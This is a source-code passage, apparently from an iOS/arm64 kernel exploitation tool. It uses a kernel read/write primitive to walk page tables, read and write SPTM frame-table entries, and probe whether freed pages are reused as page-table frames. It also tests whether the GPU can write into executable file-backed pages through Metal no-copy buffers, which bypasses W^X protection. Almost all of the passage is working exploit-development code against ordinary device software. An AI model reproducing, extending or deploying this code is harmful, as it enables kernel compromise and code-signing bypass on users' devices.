        fl_log("v1.11 recycle probe: twig arena too small");
        return;
    }
    unsigned long a2l = 0, a2d = 0, l2a = 0;
    unsigned long anonTypeHist[0x44] = {0};
    unsigned long leafTypeBefore[0x44] = {0};
    unsigned long leafTypeAfter[0x44] = {0};
    unsigned long twigTypeAfter[0x44] = {0};
    uint64_t leafFreePa0 = 0;
    int loggedTypes = 0;
    /* Real batch probe with VA tracking. */
    a2l = 0; a2d = 0; l2a = 0;
    memset(anonTypeHist, 0, sizeof(anonTypeHist));
    memset(leafTypeBefore, 0, sizeof(leafTypeBefore));
    memset(leafTypeAfter, 0, sizeof(leafTypeAfter));
    memset(twigTypeAfter, 0, sizeof(twigTypeAfter));
    for (int round = 0; round < RR; round++) {
        uint8_t *aVa[RB];
        uint64_t aPa[RB];
        int nA = 0;
        for (int b = 0; b < RB; b++) {
            aVa[b] = NULL; aPa[b] = 0;
            uint8_t *a = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                              MAP_PRIVATE | MAP_ANON, -1, 0);
            if (a == MAP_FAILED) continue;
            aVa[b] = a;
            *(volatile uint32_t *)a = 0x41410000u | (uint32_t)b;
            uint64_t pa = 0, lf = 0;
            if (fl_krw_probe_page_pa((uint64_t)a, &pa, &lf)) {
                aPa[b] = pa; nA++;
            }
        }
        for (int b = 0; b < RB; b++) {
            if (aVa[b]) munmap(aVa[b], pg);
        }
        for (int b = 0; b < RB; b++) {
            if (!aPa[b]) continue;
            uint8_t t = 0, fl = 0; uint32_t lk = 0;
            if (fl_krw_fte_read(aPa[b], &t, &fl, &lk) && t < 0x44)
                anonTypeHist[t]++;
        }
        /* Allocate 32 fresh twig leaf tables and see whether any leaf/data
         * frame equals one of the just-freed anon frames. */
        uint64_t newLeaf[RB], newData[RB];
        uint8_t *tVa[RB];
        for (int b = 0; b < RB; b++) {
            newLeaf[b] = newData[b] = 0; tVa[b] = NULL;
            size_t twigIdx = (size_t)(16 + b);
            uint8_t *tw = gPTBase + twigIdx * gTwigSpan;
            uint8_t *mp = mmap(tw, pg, PROT_READ | PROT_WRITE,
                               MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
            if (mp == MAP_FAILED) continue;
            tVa[b] = tw;
            mp[0] = 0x5A;
            uint64_t dpa = 0, lpa = 0;
            if (fl_krw_probe_page_pa((uint64_t)tw, &dpa, &lpa)) {
                newData[b] = dpa; newLeaf[b] = lpa;
            }
            for (int j = 0; j < RB; j++) {
                if (!aPa[j]) continue;
                if (newLeaf[b] && newLeaf[b] == aPa[j]) {
                    a2l++;
                    if (loggedTypes < 8) {
                        loggedTypes++;
                        fl_log("v1.11 recycle HIT anon->leaf round=%d pa=0x%llx",
                               round, (unsigned long long)aPa[j]);
                    }
                }
                if (newData[b] && newData[b] == aPa[j]) {
                    a2d++;
                    if (loggedTypes < 8) {
                        loggedTypes++;
                        fl_log("v1.11 recycle HIT anon->data round=%d pa=0x%llx",
                               round, (unsigned long long)aPa[j]);
                    }
                }
            }
        }
        for (int b = 0; b < RB; b++) {
            if (tVa[b]) {
                (void)mmap(tVa[b], pg, PROT_NONE,
                           MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
            }
        }
        /* Direction B: create 32 twig leaf tables, record their FTE types,
         * free them, then allocate 32 anon pages and test for reuse. */
        uint64_t bLeaf[RB];
        uint8_t *bVa[RB];
        for (int b = 0; b < RB; b++) {
            bLeaf[b] = 0; bVa[b] = NULL;
            size_t twigIdx = (size_t)(16 + b);
            uint8_t *tw = gPTBase + twigIdx * gTwigSpan;
            uint8_t *mp = mmap(tw, pg, PROT_READ | PROT_WRITE,
                               MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
            if (mp == MAP_FAILED) continue;
            bVa[b] = tw;
            mp[0] = 0x6B;
            uint64_t dpa = 0, lpa = 0;
            if (fl_krw_probe_page_pa((uint64_t)tw, &dpa, &lpa)) {
                bLeaf[b] = lpa;
                uint8_t t = 0, fl = 0; uint32_t lk = 0;
                if (fl_krw_fte_read(lpa, &t, &fl, &lk) && t < 0x44)
                    leafTypeBefore[t]++;
            }
        }
        for (int b = 0; b < RB; b++) {
            if (bVa[b]) {
                (void)mmap(bVa[b], pg, PROT_NONE,
                           MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
            }
        }
        if (!leafFreePa0)
            for (int b = 0; b < RB; b++)
                if (bLeaf[b]) { leafFreePa0 = bLeaf[b]; break; }
        for (int b = 0; b < RB; b++) {
            if (!bLeaf[b]) continue;
            uint8_t t = 0, fl = 0; uint32_t lk = 0;
            if (fl_krw_fte_read(bLeaf[b], &t, &fl, &lk) && t < 0x44)
                leafTypeAfter[t]++;
        }
        uint64_t aPaB[RB];
        uint8_t *aVaB[RB];
        for (int b = 0; b < RB; b++) {
            aVaB[b] = NULL; aPaB[b] = 0;
            uint8_t *a = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                              MAP_PRIVATE | MAP_ANON, -1, 0);
            if (a == MAP_FAILED) continue;
            aVaB[b] = a;
            *(volatile uint32_t *)a = 0x42420000u | (uint32_t)b;
            uint64_t pa = 0, lf = 0;
            if (fl_krw_probe_page_pa((uint64_t)a, &pa, &lf)) {
                aPaB[b] = pa;
                for (int j = 0; j < RB; j++) {
                    if (bLeaf[j] && pa == bLeaf[j]) {
                        l2a++;
                        if (loggedTypes < 8) {
                            loggedTypes++;
                            fl_log("v1.11 recycle HIT leaf->anon round=%d pa=0x%llx",
                                   round, (unsigned long long)pa);
                        }
                    }
                }
                uint8_t t = 0, fl = 0; uint32_t lk = 0;
                if (fl_krw_fte_read(pa, &t, &fl, &lk) && t < 0x44)
                    twigTypeAfter[t]++;
            }
        }
        for (int b = 0; b < RB; b++) {
            if (aVaB[b]) munmap(aVaB[b], pg);
        }
        sched_yield();
    }
    unsigned long total = (unsigned long)RR * (unsigned long)RB;
    atomic_store_explicit(&gFL_RecycleIters, total, memory_order_relaxed);
    atomic_store_explicit(&gFL_RecycleAnonToLeaf, a2l, memory_order_relaxed);
    atomic_store_explicit(&gFL_RecycleAnonToData, a2d, memory_order_relaxed);
    atomic_store_explicit(&gFL_RecycleLeafToAnon, l2a, memory_order_relaxed);
    fl_log("v1.11 recycle probe: attempts=%lu anon_to_leaf=%lu anon_to_data=%lu "
           "leaf_to_anon=%lu", total, a2l, a2d, l2a);
    /* FTE type histograms: compactly report non-zero buckets. */
    for (int t = 0; t < 0x44; t++) {
        if (anonTypeHist[t])
            fl_log("v1.11 fte anon-freed type=0x%02x(%s) n=%lu", t,
                   fl_fte_type_name((uint8_t)t), anonTypeHist[t]);
    }
    for (int t = 0; t < 0x44; t++) {
        if (leafTypeBefore[t])
            fl_log("v1.11 fte leaf-before type=0x%02x(%s) n=%lu", t,
                   fl_fte_type_name((uint8_t)t), leafTypeBefore[t]);
    }
    for (int t = 0; t < 0x44; t++) {
        if (leafTypeAfter[t])
            fl_log("v1.11 fte leaf-after type=0x%02x(%s) n=%lu", t,
                   fl_fte_type_name((uint8_t)t), leafTypeAfter[t]);
    }
    for (int t = 0; t < 0x44; t++) {
        if (twigTypeAfter[t])
            fl_log("v1.11 fte anon-new type=0x%02x(%s) n=%lu", t,
                   fl_fte_type_name((uint8_t)t), twigTypeAfter[t]);
    }
    (void)leafFreePa0;
#else
    fl_log("v1.11 recycle probe: unavailable (no Terminus)");
#endif
}

static void fl_krw_record_reclaim_probe(int worker, int slot,
                                        bool haveSlot, uint64_t slotPa,
                                        bool haveTwig, uint64_t twigLeafPa,
                                        uint64_t twigDataPa)
{
    atomic_fetch_add_explicit(&gFL_ReuseChecks, 1, memory_order_relaxed);
    if (!haveSlot) {
        atomic_fetch_add_explicit(&gFL_ReuseMissSlot, 1,
                                  memory_order_relaxed);
        return;
    }
    if (!haveTwig) {
        atomic_fetch_add_explicit(&gFL_ReuseMissTwig, 1,
                                  memory_order_relaxed);
        return;
    }
    atomic_fetch_add_explicit(&gFL_ReuseValid, 1, memory_order_relaxed);
    bool l3Hit = (slotPa == twigLeafPa);
    bool dataHit = (slotPa == twigDataPa);
    if (l3Hit)
        atomic_fetch_add_explicit(&gFL_ReuseL3Hits, 1, memory_order_relaxed);
    if (dataHit)
        atomic_fetch_add_explicit(&gFL_ReuseDataHits, 1, memory_order_relaxed);
    if (l3Hit || dataHit) {
        unsigned long n = atomic_fetch_add_explicit(&gFL_ReuseHitLogs, 1,
                                                    memory_order_relaxed);
        if (n < 12) {
            fl_log("krw reuse hit worker=%d slot=%d slotPa=0x%llx "
                   "l3Pa=0x%llx dataPa=0x%llx l3hit=%d datahit=%d",
                   worker, slot, slotPa, twigLeafPa, twigDataPa,
                   l3Hit ? 1 : 0, dataHit ? 1 : 0);
        }
    }
}

// Sample the fixed RX/RW file-worker slots while they are stable (both maps
// faulted, after mprotect toggles, before teardown). On arm64 16K pages the
// expected permission bits are:
//   RX: AP[2] (bit 7) = 1 read-only, UXN (bit 54) = 0 executable
//   RW: UXN (bit 54) = 1 non-executable (PTE may be read-only for COW)
static void fl_krw_check_file_ptes(void)
{
    if (atomic_load_explicit(&gFL_V40DiagMode, memory_order_relaxed)) return;
    if (!gFLKRW.active || !gPageSize) return;
    for (int k = 0; k < 2; k++) {
        if (!atomic_load_explicit(&gFL_FileStable[k],
                                  memory_order_acquire)) continue;
        unsigned long gen =
            atomic_load_explicit(&gFL_FileGen[k], memory_order_acquire);
        uint64_t rxBase = (uint64_t)atomic_load_explicit(&gFL_FileRxVa[k],
                                                         memory_order_acquire);
        uint64_t rwBase = (uint64_t)atomic_load_explicit(&gFL_FileRwVa[k],
                                                         memory_order_acquire);
        if (!rxBase || !rwBase) continue;
        uint64_t rxVa = rxBase + 0x100;
        uint64_t rwVa = rwBase + 0x100;
        gFL_PteChecks++;
        uint64_t rxPte = 0, rwPte = 0, rxLeaf = 0, rwLeaf = 0;
        if (!fl_krw_pte_for_va(rxVa, &rxPte, &rxLeaf) ||
            !fl_krw_pte_for_va(rwVa, &rwPte, &rwLeaf)) {
            continue;
        }

        // Re-walk leaf tables and revalidate generation + stable + bases. A
        // worker that unmapped/recycled these VAs increments the generation
        // and clears stable before unmapping, so stale samples are discarded.
        uint64_t rxLeaf2 = 0, rwLeaf2 = 0, dummy = 0;
        if (!fl_krw_pte_for_va(rxVa, &dummy, &rxLeaf2) ||
            rxLeaf2 != rxLeaf ||
            !fl_krw_pte_for_va(rwVa, &dummy, &rwLeaf2) ||
            rwLeaf2 != rwLeaf ||
            !atomic_load_explicit(&gFL_FileStable[k],
                                  memory_order_acquire) ||
            atomic_load_explicit(&gFL_FileGen[k], memory_order_acquire) != gen ||
            (uint64_t)atomic_load_explicit(&gFL_FileRxVa[k],
                                           memory_order_acquire) != rxBase ||
            (uint64_t)atomic_load_explicit(&gFL_FileRwVa[k],
                                           memory_order_acquire) != rwBase) {
            continue;
        }
        gFL_PteValid++;
        uint8_t fteType = 0, fteFlags = 0;
        uint32_t fteLock = 0;
        bool haveType = false;
        if (gFLKRW.fte_ready) {
            uint64_t dataPa = rxPte & FL_KRW_TABLE_MASK;
            haveType = fl_krw_fte_read(dataPa, &fteType, &fteFlags, &fteLock);
            if (haveType) {
                if (gFLKRW.last_file_type >= 0 &&
                    (uint8_t)gFLKRW.last_file_type != fteType)
                    gFLKRW.file_type_changes++;
                gFLKRW.last_file_type = fteType;
            }
        }
        if (gFL_PteValid <= 6) {
            if (haveType)
                fl_log("krw pte sample worker=%d rxPte=0x%llx rwPte=0x%llx "
                       "fileType=0x%02x flags=0x%02x lock=0x%x",
                       k, rxPte, rwPte, fteType, fteFlags, fteLock);
            else
                fl_log("krw pte sample worker=%d rxPte=0x%llx rwPte=0x%llx",
                       k, rxPte, rwPte);
        }

        bool rxWritable = ((rxPte >> 7) & 1ULL) == 0;
        bool rxNonExec = ((rxPte >> 54) & 1ULL) != 0;
        bool rwExec = ((rwPte >> 54) & 1ULL) == 0;
        if (rxWritable || rxNonExec || rwExec) {
            uint64_t rx2 = 0, rw2 = 0;
            if (fl_krw_pte_for_va(rxVa, &rx2, NULL) && rx2 == rxPte &&
                fl_krw_pte_for_va(rwVa, &rw2, NULL) && rw2 == rwPte &&
                atomic_load_explicit(&gFL_FileStable[k],
                                     memory_order_acquire) &&
                atomic_load_explicit(&gFL_FileGen[k],
                                     memory_order_acquire) == gen) {
                atomic_fetch_add_explicit(&gFL_Anomalies, 1,
                                          memory_order_relaxed);
                fl_log("PTE W^X anomaly worker=%d rxPte=0x%llx rwPte=0x%llx",
                       k, rxPte, rwPte);
            }
        }
    }
}

static bool fl_krw_fte_read(uint64_t pa, uint8_t *type, uint8_t *flags,
                            uint32_t *lock)
{
    uint64_t raw = 0;
    if (!fl_krw_fte_raw(pa, &raw, NULL)) return false;
    if (type) *type = (uint8_t)((raw >> 16) & 0xff);
    if (flags) *flags = (uint8_t)((raw >> 24) & 0xff);
    if (lock) *lock = (uint32_t)(raw & 0xffff);
    return true;
}

static bool fl_krw_fte_raw(uint64_t pa, uint64_t *lo, uint64_t *hi)
{
    if (!gFLKRW.fte_ready || !gFLKRW.frame_table ||
        !gFLKRW.vm_first_phys) return false;
    if (pa < gFLKRW.vm_first_phys) return false;
    uint64_t off = pa - gFLKRW.vm_first_phys;
    if (off > (1ULL << 40)) return false;
    uint64_t idx = off >> 14;
    if (idx > (1ULL << 26)) return false;
    uint64_t entry = gFLKRW.frame_table + idx * 16ULL;
    uint64_t raw0 = 0, raw1 = 0;
    if (!fl_krw_rd64(entry, &raw0)) return false;
    if (hi && !fl_krw_rd64(entry + 8ULL, &raw1)) return false;
    if (lo) *lo = raw0;
    if (hi) *hi = raw1;
    return true;
}

static bool fl_krw_fte_write_lo(uint64_t pa, uint64_t lo)
{
    if (!gFLKRW.fte_ready || !gFLKRW.frame_table ||
        !gFLKRW.vm_first_phys) return false;
    if (pa < gFLKRW.vm_first_phys) return false;
    uint64_t off = pa - gFLKRW.vm_first_phys;
    if (off > (1ULL << 40)) return false;
    uint64_t idx = off >> 14;
    if (idx > (1ULL << 26)) return false;
    uint64_t entry = gFLKRW.frame_table + idx * 16ULL;
    return krw_kwritebuf(entry, &lo, sizeof(lo)) == KRWStatusOK;
}

static bool fl_v40_krw_active(void)
{
    return gFLKRW.active != 0;
}

static bool fl_v40_fte_raw(uint64_t pa, uint64_t *lo, uint64_t *hi)
{
    return fl_krw_fte_raw(pa, lo, hi);
}

static void fl_probe_fte_raw(const char *tag, uint64_t va)
{
    uint64_t pa = 0, leaf = 0, lo = 0, hi = 0;
    if (!fl_krw_probe_page_pa(va, &pa, &leaf)) {
        fl_log("gpu-exec probe: %s va=0x%llx pte walk failed",
               tag, (unsigned long long)va);
        return;
    }
    if (!fl_krw_fte_raw(pa, &lo, &hi)) {
        fl_log("gpu-exec probe: %s va=0x%llx pa=0x%llx fte read failed",
               tag, (unsigned long long)va, (unsigned long long)pa);
        return;
    }
    fl_log("gpu-exec probe: %s va=0x%llx pa=0x%llx lo=0x%016llx "
           "hi=0x%016llx type=0x%02x flags=0x%02x lock=0x%04x",
           tag, (unsigned long long)va, (unsigned long long)pa,
           (unsigned long long)lo, (unsigned long long)hi,
           (unsigned)((lo >> 16) & 0xff), (unsigned)((lo >> 24) & 0xff),
           (unsigned)(lo & 0xffff));
}

static int fl_make_exec_copy(const char *dst, bool *used_clone,
                            int *clone_err_out, int *copy_err_out)
{
    int ce = 0, cpe = 0;
    unlink(dst);
    if (clonefile(gFL_ExePath, dst, 0) == 0) {
        if (used_clone) *used_clone = true;
        if (clone_err_out) *clone_err_out = 0;
        if (copy_err_out) *copy_err_out = 0;
        return 0;
    }
    ce = errno;
    if (copyfile(gFL_ExePath, dst, NULL, COPYFILE_ALL) == 0) {
        if (used_clone) *used_clone = false;
        if (clone_err_out) *clone_err_out = ce;
        if (copy_err_out) *copy_err_out = 0;
        return 0;
    }
    cpe = errno;
    if (used_clone) *used_clone = false;
    if (clone_err_out) *clone_err_out = ce;
    if (copy_err_out) *copy_err_out = cpe;
    return -1;
}

static bool fl_try_safe_exec_path(const char *tag, const char *path)
{
    if (!path || !*path || !gPageSize) return false;
    int fd = open(path, O_RDONLY);
    if (fd < 0) {
        fl_log("gpu-exec probe: %s open failed errno=%d", tag, errno);
        return false;
    }
    uint8_t *m = mmap(NULL, gPageSize, PROT_READ | PROT_EXEC,
                      MAP_PRIVATE, fd, 0);
    int merr = errno;
    if (m == MAP_FAILED) {
        fl_log("gpu-exec probe: %s map RX failed errno=%d", tag, merr);
        close(fd);
        return false;
    }
    volatile uint8_t x = m[0]; (void)x;
    fl_log("gpu-exec probe: %s map RX ok path=%s", tag, path);
    fl_probe_fte_raw(tag, (uint64_t)m);
    munmap(m, gPageSize);
    close(fd);
    if (!atomic_load_explicit(&gFL_SafeExecValid, memory_order_acquire)) {
        strlcpy(gFL_SafeExecPath, path, sizeof(gFL_SafeExecPath));
        atomic_store_explicit(&gFL_SafeExecValid, 1, memory_order_release);
    }
    return true;
}

static bool fl_krw_probe_gpu_exec(void)
{
#if SPTM_FL_HAVE_TERMINUS
    if (!gFLKRW.active || !gPageSize) {
        fl_log("gpu-exec probe: skipped (krw=%d pg=%zu)",
               gFLKRW.active ? 1 : 0, gPageSize);
        return true;
    }
    if (!gFL_ExePath[0]) {
        fl_log("gpu-exec probe: no executable path");
        return false;
    }
    const size_t pg = gPageSize;
    bool copy_rx_ok = false;
    int fd = open(gFL_ExePath, O_RDONLY);
    if (fd < 0) {
        fl_log("gpu-exec probe: open(%s) failed errno=%d", gFL_ExePath, errno);
        return false;
    }

    // 1. Live app executable page 0 (header page), read-only faults only.
    uint8_t *rx = mmap(NULL, pg, PROT_READ | PROT_EXEC, MAP_PRIVATE, fd, 0);
    if (rx != MAP_FAILED) {
        volatile uint8_t x = rx[0]; (void)x;
        fl_log("gpu-exec probe: app map RX page0 ok");
        fl_probe_fte_raw("app-exec-rx", (uint64_t)rx);
        strlcpy(gFL_SafeExecPath, gFL_ExePath, sizeof(gFL_SafeExecPath));
        atomic_store_explicit(&gFL_SafeExecValid, 1, memory_order_release);
        copy_rx_ok = true;
        fl_log("gpu-exec probe: using live executable page0 as safe GPU write target");
    } else {
        fl_log("gpu-exec probe: app map RX page0 failed errno=%d", errno);
    }

    uint8_t *ro = mmap(NULL, pg, PROT_READ, MAP_PRIVATE, fd, 0);
    if (ro != MAP_FAILED) {
        volatile uint8_t x = ro[0]; (void)x;
        fl_probe_fte_raw("app-file-ro", (uint64_t)ro);
        munmap(ro, pg);
    }

    uint8_t *rw = mmap(NULL, pg, PROT_READ | PROT_WRITE, MAP_PRIVATE, fd, 0);
    if (rw != MAP_FAILED) {
        volatile uint8_t x = rw[0]; (void)x;
        fl_probe_fte_raw("app-exec-rw-read", (uint64_t)rw);
        munmap(rw, pg);
    }

    if (!copy_rx_ok) {
    // 2. Try app-bundle resident safe executable pages first.
    NSString *resDylib = [[NSBundle mainBundle] pathForResource:@"libexecprobe"
                                                         ofType:@"dylib"];
    NSString *resBin = [[NSBundle mainBundle] pathForResource:@"exec_page"
                                                       ofType:@"bin"];
    bool bundle_candidate_ok = false;
    if (resDylib.length &&
        fl_try_safe_exec_path("bundle-dylib-rx", resDylib.fileSystemRepresentation))
        bundle_candidate_ok = true;
    if (resBin.length &&
        fl_try_safe_exec_path("bundle-bin-rx", resBin.fileSystemRepresentation))
        bundle_candidate_ok = true;

    if (bundle_candidate_ok) copy_rx_ok = true;

    if (!bundle_candidate_ok) {
        // 2b. Fallback: temporary copy of the executable: clonefile then copyfile.
        NSString *tmpPath = [NSTemporaryDirectory()
            stringByAppendingPathComponent:@"sptm-exec-copy-XXXXXX"];
        char *tmpl = strdup(tmpPath.fileSystemRepresentation);
        int cfd = tmpl ? mkstemp(tmpl) : -1;
        if (cfd >= 0) {
            close(cfd);
            unlink(tmpl);
            bool used_clone = false;
            int ce = 0, cpe = 0;
            int cres = fl_make_exec_copy(tmpl, &used_clone, &ce, &cpe);
            if (cres == 0) {
                fl_log("gpu-exec probe: temp copy created via %s (clone_errno=%d)",
                       used_clone ? "clonefile" : "copyfile", ce);
                int cfd2 = open(tmpl, O_RDONLY);
                if (cfd2 >= 0) {
                    uint8_t *crx = mmap(NULL, pg, PROT_READ | PROT_EXEC,
                                        MAP_PRIVATE, cfd2, 0);
                    int cmerr = errno;
                    if (crx != MAP_FAILED) {
                        volatile uint8_t x = crx[0]; (void)x;
                        copy_rx_ok = true;
                        fl_log("gpu-exec probe: temp copy RX ok");
                        fl_probe_fte_raw("copy-exec-rx", (uint64_t)crx);
                        munmap(crx, pg);
                    } else {
                        fl_log("gpu-exec probe: temp copy RX failed errno=%d", cmerr);
                    }
                    close(cfd2);
                }
            } else {
                fl_log("gpu-exec probe: clonefile failed errno=%d, copyfile failed errno=%d",
                       ce, cpe);
            }
            unlink(tmpl);
        } else {
            fl_log("gpu-exec probe: mkstemp copy failed errno=%d", errno);
        }
        free(tmpl);

    }

    }

    if (rx != MAP_FAILED) munmap(rx, pg);
    close(fd);
    return copy_rx_ok;
#else
    return true;
#endif
}

static void fl_gpu_write_control(void)
{
    if (!gMTLDevice || !gFLGMMU) return;
    id<MTLBuffer> ctl = [gMTLDevice newBufferWithLength:256
                                                options:MTLResourceStorageModeShared];
    if (!ctl) {
        fl_log("gpu-write-control: newBufferWithLength failed");
        return;
    }
    uint32_t *cp = (uint32_t *)ctl.contents;
    for (int i = 0; i < 64; i++) cp[i] = 0x11223344u;
    uint32_t marker[64];
    for (int i = 0; i < 64; i++) marker[i] = 0x57524954u;
    NSError *werr = nil;
    BOOL wok = [gFLGMMU legacyCopyWordsToBuffer:ctl
                                       fromBytes:marker
                                       wordCount:64
                                           error:&werr];
    NSError *rerr = nil;
    BOOL rok = [gFLGMMU legacyCopyFrom:ctl words:64 error:&rerr];
    uint32_t got = 0;
    if (rok && gFLGMMU.scratch)
        memcpy(&got, gFLGMMU.scratch.contents, sizeof(got));
    fl_log("gpu-write-control: write_ok=%d read_ok=%d got=0x%08x changed=%d werr=%s rerr=%s",
           wok ? 1 : 0, rok ? 1 : 0, got,
           got == 0x57524954u ? 1 : 0,
           werr ? werr.localizedDescription.UTF8String : "?",
           rerr ? rerr.localizedDescription.UTF8String : "?");
}

static void fl_gpu_nocopy_control(void)
{
    if (!gMTLDevice || !gFLGMMU || !gPageSize) return;
    const size_t pg = gPageSize;
    void *anon = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                      MAP_PRIVATE | MAP_ANON, -1, 0);
    if (anon == MAP_FAILED) {
        fl_log("gpu-write-nocopy-control: anon mmap failed errno=%d", errno);
        return;
    }
    uint32_t *ap = (uint32_t *)anon;
    for (int i = 0; i < 64; i++) ap[i] = 0x11223344u;
    id<MTLBuffer> b =
        [gMTLDevice newBufferWithBytesNoCopy:anon
                                      length:pg
                                     options:MTLResourceStorageModeShared
                                 deallocator:^(void *q, NSUInteger l) {
        (void)q; (void)l;
    }];
    fl_log("gpu-write-nocopy-control: no-copy buffer=%s", b ? "ok" : "nil");
    if (b) {
        NSError *perr = nil;
        BOOL pok = [gFLGMMU legacyCopyFrom:b words:64 error:&perr];
        uint32_t before = 0;
        if (pok && gFLGMMU.scratch)
            memcpy(&before, gFLGMMU.scratch.contents, sizeof(before));
        uint32_t marker[64];
        for (int i = 0; i < 64; i++) marker[i] = 0x57524954u;
        NSError *werr = nil;
        BOOL wok = [gFLGMMU legacyCopyWordsToBuffer:b
                                           fromBytes:marker
                                           wordCount:64
                                               error:&werr];
        NSError *verr = nil;
        BOOL vok = [gFLGMMU legacyCopyFrom:b words:64 error:&verr];
        uint32_t after = 0;
        if (vok && gFLGMMU.scratch)
            memcpy(&after, gFLGMMU.scratch.contents, sizeof(after));
        fl_log("gpu-write-nocopy-control: prime=%d before=0x%08x write_ok=%d "
               "after=0x%08x changed=%d read_ok=%d werr=%s verr=%s",
               pok ? 1 : 0, before, wok ? 1 : 0, after,
               after == 0x57524954u ? 1 : 0, vok ? 1 : 0,
               werr ? werr.localizedDescription.UTF8String : "?",
               verr ? verr.localizedDescription.UTF8String : "?");
        b = nil;
    }
    munmap(anon, pg);
}

static bool fl_gpu_exec_write_test(void)
{
    if (!gMTLDevice || !gFLGMMU || !gPageSize || !gFL_ExePath[0]) {
        fl_log("gpu-write-test: skipped (metal=%d gmmu=%d pg=%zu)",
               gMTLDevice ? 1 : 0, gFLGMMU ? 1 : 0, gPageSize);
        return true;
    }
    const size_t pg = gPageSize;
    bool copy_rx_ok = false;
    uint8_t *copy_rx = MAP_FAILED;
    char *tmpl = NULL;

    fl_gpu_write_control();
    fl_gpu_nocopy_control();

    const char *safePath = atomic_load_explicit(&gFL_SafeExecValid,
                                                memory_order_acquire)
        ? gFL_SafeExecPath : NULL;
    if (safePath) {
        fl_log("gpu-write-test: using safe executable path=%s (RX alias)", safePath);
        int sfd = open(safePath, O_RDONLY);
        if (sfd >= 0) {
            copy_rx = mmap(NULL, pg, PROT_READ | PROT_EXEC, MAP_PRIVATE, sfd, 0);
            int serr = errno;
            if (copy_rx != MAP_FAILED) {
                volatile uint8_t t = copy_rx[0]; (void)t;
                copy_rx_ok = true;
                fl_log("gpu-write-test: safe path RX ok");
                close(sfd);
            } else {
                fl_log("gpu-write-test: safe path RX failed errno=%d", serr);
                close(sfd);
            }
        } else {
            fl_log("gpu-write-test: safe path open failed errno=%d", errno);
        }
    }

    if (!copy_rx_ok) {
        NSString *tmpPath = [NSTemporaryDirectory()
            stringByAppendingPathComponent:@"sptm-exec-gpu-XXXXXX"];
        tmpl = strdup(tmpPath.fileSystemRepresentation);
        int cfd = tmpl ? mkstemp(tmpl) : -1;
        if (cfd >= 0) {
            close(cfd);
            unlink(tmpl);
            bool used_clone = false;
            int ce = 0, cpe = 0;
            int cres = fl_make_exec_copy(tmpl, &used_clone, &ce, &cpe);
            if (cres == 0) {
                fl_log("gpu-write-test: temp copy via %s (clone_errno=%d)",
                       used_clone ? "clonefile" : "copyfile", ce);
                int cfd2 = open(tmpl, O_RDONLY);
                if (cfd2 >= 0) {
                    copy_rx = mmap(NULL, pg, PROT_READ | PROT_EXEC,
                                   MAP_PRIVATE, cfd2, 0);
                    int mcerr = errno;
                    if (copy_rx != MAP_FAILED) {
                        volatile uint8_t t = copy_rx[0]; (void)t;
                        copy_rx_ok = true;
                        fl_log("gpu-write-test: temp copy RX ok");
                    } else {
                        fl_log("gpu-write-test: temp copy RX map failed errno=%d", mcerr);
                    }
                    close(cfd2);
                }
            } else {
                fl_log("gpu-write-test: clonefile failed errno=%d, copyfile failed errno=%d",
                       ce, cpe);
            }
        } else {
            fl_log("gpu-write-test: mkstemp failed errno=%d", errno);
        }
    }

    if (copy_rx != MAP_FAILED) {
        // Save bytes BEFORE the GPU wires this executable page for I/O.
        // Once wired, XNU rejects re-establishing a CPU executable mapping
        // (SIGBUS: executable mapping of page already wired for I/O), so never
        // access copy_rx from the CPU after creating the no-copy MTLBuffer.
        uint8_t saved[256];
        memcpy(saved, copy_rx, sizeof(saved));
        uint32_t origWord = 0;
        memcpy(&origWord, saved, sizeof(origWord));
        fl_log("gpu-write-test: copy RX mapped origWord=0x%08x (saved before GPU wire)",
               origWord);
        id<MTLBuffer> b =
            [gMTLDevice newBufferWithBytesNoCopy:copy_rx
                                          length:pg
                                         options:MTLResourceStorageModeShared
                                     deallocator:^(void *p, NSUInteger l) {
            (void)p; (void)l;
        }];
        fl_log("gpu-write-test: EXEC copy no-copy buffer=%s", b ? "ok" : "nil");
        if (b) {
            NSError *err = nil;
            BOOL primeOk = [gFLGMMU legacyCopyFrom:b words:pg / 4 error:&err];
            fl_log("gpu-write-test: prime ok=%d err=%s",
                   primeOk ? 1 : 0,
                   err ? err.localizedDescription.UTF8String : "?");
            uint32_t marker[64];
            for (int i = 0; i < 64; i++) marker[i] = 0x57524954u;
            NSError *werr = nil;
            BOOL wok = [gFLGMMU legacyCopyWordsToBuffer:b
                                               fromBytes:marker
                                               wordCount:64
                                                   error:&werr];
            NSError *verr = nil;
            BOOL vok = [gFLGMMU legacyCopyFrom:b words:64 error:&verr];
            uint32_t afterWord = 0;
            if (vok && gFLGMMU.scratch)
                memcpy(&afterWord, gFLGMMU.scratch.contents, sizeof(afterWord));
            fl_log("gpu-write-test: GPU WRITE ok=%d before=0x%08x after_gpu_read=0x%08x "
                   "changed=%d gpu_read_ok=%d werr=%s verr=%s",
                   wok ? 1 : 0, origWord, afterWord,
                   afterWord == 0x57524954u ? 1 : 0, vok ? 1 : 0,
                   werr ? werr.localizedDescription.UTF8String : "?",
                   verr ? verr.localizedDescription.UTF8String : "?");
            NSError *rerr = nil;
            BOOL rok = [gFLGMMU legacyCopyWordsToBuffer:b
                                               fromBytes:saved
                                               wordCount:64
                                                   error:&rerr];
            NSError *v2err = nil;
            BOOL v2ok = [gFLGMMU legacyCopyFrom:b words:64 error:&v2err];
            uint32_t restoredWord = 0;
            if (v2ok && gFLGMMU.scratch)
                memcpy(&restoredWord, gFLGMMU.scratch.contents, sizeof(restoredWord));
            fl_log("gpu-write-test: restore ok=%d restored_gpu_read=0x%08x "
                   "match_orig=%d gpu_read_ok=%d rerr=%s v2err=%s",
                   rok ? 1 : 0, restoredWord,
                   restoredWord == origWord ? 1 : 0, v2ok ? 1 : 0,
                   rerr ? rerr.localizedDescription.UTF8String : "?",
                   v2err ? v2err.localizedDescription.UTF8String : "?");
            b = nil;
        }
        munmap(copy_rx, pg);
        copy_rx = MAP_FAILED;
    } else {
        fl_log("gpu-write-test: no safe executable mapping available; "
               "aborting GPU executable write test");
    }
    if (tmpl) {
        unlink(tmpl);
        free(tmpl);
    }
    return copy_rx_ok;
}

static void fl_gpu_rw_alias_write_test(void)
{
    if (!gMTLDevice || !gFLGMMU || !gPageSize) return;
